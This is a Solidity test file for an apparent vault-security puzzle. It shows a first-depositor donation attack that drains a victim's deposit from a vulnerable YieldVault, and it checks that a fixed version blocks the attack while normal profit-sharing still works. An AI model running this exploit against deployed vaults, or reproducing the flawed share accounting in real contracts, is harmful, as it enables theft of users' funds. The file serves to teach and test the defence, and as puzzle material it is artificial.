// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {YieldVault} from "../src/YieldVault.sol";
import {YieldVaultFixed} from "../src/YieldVaultFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IV { function deposit() external payable; function withdraw(uint256) external; function sharesOf(address) external view returns (uint256); }
contract Puzzle020Test {
    address thief = address(0xBAD); address victim = address(0xB0B);
    function _deploy(bool f) internal returns (IV v) { v = f ? IV(payable(address(new YieldVaultFixed()))) : IV(payable(address(new YieldVault()))); }
    // thief is the first depositor (1 wei), then "donates" 10 ETH straight to the vault, then the victim deposits 10 ETH
    function _attack(IV v) internal returns (uint256 thiefOut, uint256 victimOut) {
        vm.deal(thief, 10 ether + 1); vm.deal(victim, 10 ether);
        vm.prank(thief); v.deposit{value: 1}();
        vm.prank(thief); (bool ok, ) = address(v).call{value: 10 ether}(""); require(ok);
        vm.prank(victim); v.deposit{value: 10 ether}();
        uint256 s = v.sharesOf(thief); vm.prank(thief); v.withdraw(s); thiefOut = thief.balance;
        s = v.sharesOf(victim); if (s > 0) { vm.prank(victim); v.withdraw(s); } victimOut = victim.balance;
    }
    function test_exploitWorksOnVulnerable() public { (uint256 t, uint256 w) = _attack(_deploy(false)); require(t == 20 ether + 1 && w == 0, "victim got 0 shares, thief took everything"); }
    function test_exploitFailsOnFixed() public { (uint256 t, uint256 w) = _attack(_deploy(true)); require(t < 10 ether && w >= 9.99 ether, "attack loses money, victim made whole"); }
    function _normal(IV v) internal { address a = address(0xA11CE); vm.deal(a, 1 ether); vm.deal(victim, 3 ether);
        vm.prank(a); v.deposit{value: 1 ether}(); vm.prank(victim); v.deposit{value: 3 ether}();
        (bool ok, ) = address(v).call{value: 4 ether}(""); require(ok); // profit doubles the share price
        uint256 s = v.sharesOf(a); vm.prank(a); v.withdraw(s); s = v.sharesOf(victim); vm.prank(victim); v.withdraw(s);
        require(a.balance >= 2 ether - 1e6 && a.balance <= 2 ether && victim.balance >= 6 ether - 1e6 && victim.balance <= 6 ether + 1e6, "fair split of the profit"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
    receive() external payable {}
}
